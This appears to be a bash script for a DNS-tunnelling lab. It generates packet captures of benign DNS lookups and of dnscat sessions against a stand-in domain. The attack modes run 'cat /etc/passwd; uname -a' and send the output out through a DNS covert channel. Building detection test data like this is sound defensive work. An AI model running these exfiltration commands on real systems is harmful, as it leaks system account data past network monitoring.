#!/bin/bash
# One branch per trace (MODE = trace name without .pcap); an unknown mode fails.
set -u
host="$1"; mode="$2"
sleep 4
VIP=$(getent hosts "$host" | awk '{print $1}')
echo "victim=$VIP mode=$mode"
sleep 4   # Ruby server start-up
run() { timeout 40 "$@"; rc=$?; [ $rc -eq 124 ] && rc=0; return $rc; }
case "$mode" in
  attack)         # domain mode: queries are <hex>.updates.example.net, sent straight to the server address
    run dnscat --dns "server=$VIP,port=53,domain=updates.example.net" --secret=labsecret --exec "sh -c 'cat /etc/passwd; uname -a; sleep 20'" || exit 1 ;;
  attack-direct)  # no domain: dnscat2 prefixes every query name with "dnscat."
    run dnscat --dns "server=$VIP,port=53" --secret=labsecret --exec "sh -c 'cat /etc/passwd; uname -a; sleep 20'" || exit 1 ;;
  attack-plain)   # domain mode without encryption (--no-encryption): the session is established, exec output and 1 s polls follow
    run dnscat --dns "server=$VIP,port=53,domain=updates.example.net" --no-encryption --exec "sh -c 'cat /etc/passwd; uname -a; sleep 25'" || exit 1 ;;
  benign)
    Q() { dig +time=2 +tries=1 @"$VIP" "$@" >/dev/null || true; sleep 0.2; }
    for n in www.google.com www.microsoft.com update.microsoft.com login.live.com www.amazon.com d2v9k5x3abc8.cloudfront.net e8218.dscb1.akamaiedge.net fp-afd-nocache.azureedge.net ocsp.digicert.com time.windows.com; do Q A $n; Q AAAA $n; done
    Q MX example.com; Q TXT example.com; Q TXT selector1._domainkey.example.com; Q CNAME www.example.org; Q SRV _ldap._tcp.corp.example; Q PTR 10.2.0.192.in-addr.arpa
    Q TXT 44d88612fea8a8f36de82e1278abb02f.malware.hash.cymru.com     # one MD5 hash lookup (hex label)
    Q A 0123456789abcdef0123456789abcdef.analytics.example.net        # one hex tracking subdomain
    Q TXT 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f.sha256.example-av.net
    Q +noedns A www.wikipedia.org; Q +noedns A intranet.corp.example ;;
  *) echo "Error: mode '$mode' has no branch in gen.sh" >&2; exit 2;;
esac
